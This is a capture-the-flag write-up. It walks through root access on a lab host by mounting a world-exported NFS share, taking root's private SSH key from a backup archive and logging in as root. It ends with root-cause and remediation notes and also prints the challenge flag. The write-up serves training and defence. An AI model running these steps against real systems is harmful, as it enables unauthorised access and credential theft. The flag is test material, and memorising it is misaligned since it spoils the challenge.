# NFS Misconfiguration — Privilege Escalation CTF

**Difficulty:** Medium
**Category:** Linux Escalation
**Target:** `172.31.13.222`

## Flag

```
ctf{ahr2uipeaz8veiDez7ei0oe5ea7aem7A}
```

## Summary

The target exposed an NFS share (`/var/share`) to any host (`*`), with world-readable/writable permissions. The share contained a leftover backup archive (`package.tar.gz`) of root's home directory, including root's private SSH key. Extracting the key allowed direct SSH authentication as `root`.

## Steps

### 1. Port scan

```bash
nmap -sV -p 111,2049 172.31.13.222
nmap -sV 172.31.13.222
```

Found:
- `22/tcp` — OpenSSH 8.4p1 (Debian)
- `111/tcp` — rpcbind
- `2049/tcp` — NFS (v3-4)

### 2. Enumerate NFS exports

```bash
showmount -e 172.31.13.222
```

Result:
```
Export list for 172.31.13.222:
/var/share *
```

The `*` indicates the share is exported to **any** client, with no IP/host restriction.

### 3. Mount the share

```bash
mkdir -p /tmp/nfs_mount
sudo mount -t nfs 172.31.13.222:/var/share /tmp/nfs_mount -o nolock
ls -la /tmp/nfs_mount
```

Output:
```
-rwxrwxrwx  1 root root 2351 Sep 25  2023 package.tar.gz
```

The mount turned out to be **read-only** (root-squash test with `touch` failed), so exploitation pivoted from a `no_root_squash` SUID trick to inspecting the exposed file itself.

### 4. Inspect the archive

```bash
cp /tmp/nfs_mount/package.tar.gz /tmp/
tar -tvf /tmp/package.tar.gz
```

The archive was a backup of `root`'s home directory, including:
- `root/.ssh/id_ecdsa` (private key)
- `root/.ssh/authorized_keys`
- `root/.ssh/id_ecdsa.pub`
- `.bash_history`, `.viminfo`, `.bashrc`, `.profile`

### 5. Extract and use the private key

```bash
mkdir /tmp/extracted
tar -xvf /tmp/package.tar.gz -C /tmp/extracted
chmod 600 /tmp/extracted/root/.ssh/id_ecdsa
ssh -i /tmp/extracted/root/.ssh/id_ecdsa root@172.31.13.222
```

Result: authenticated directly as `root` — no passphrase required.

### 6. Retrieve the flag

```bash
cat /root/flag.txt
```

## Root Cause

- NFS export `/var/share` was shared with no access restriction (`*`).
- A sensitive backup archive containing root's private SSH key was left inside a publicly accessible share.
- The private key had no passphrase protection.

## Remediation

- Restrict NFS exports to specific trusted hosts/subnets (`/var/share  10.0.0.0/24(ro)`), never `*`.
- Never store credential material (SSH keys, password files, backups of home directories) inside shared/exported directories.
- Enforce passphrases on private keys, or use `ssh-agent`/hardware-backed keys instead of unprotected key files.
- Regularly audit NFS export configurations (`/etc/exports`) and rotate any credentials exposed via misconfiguration.
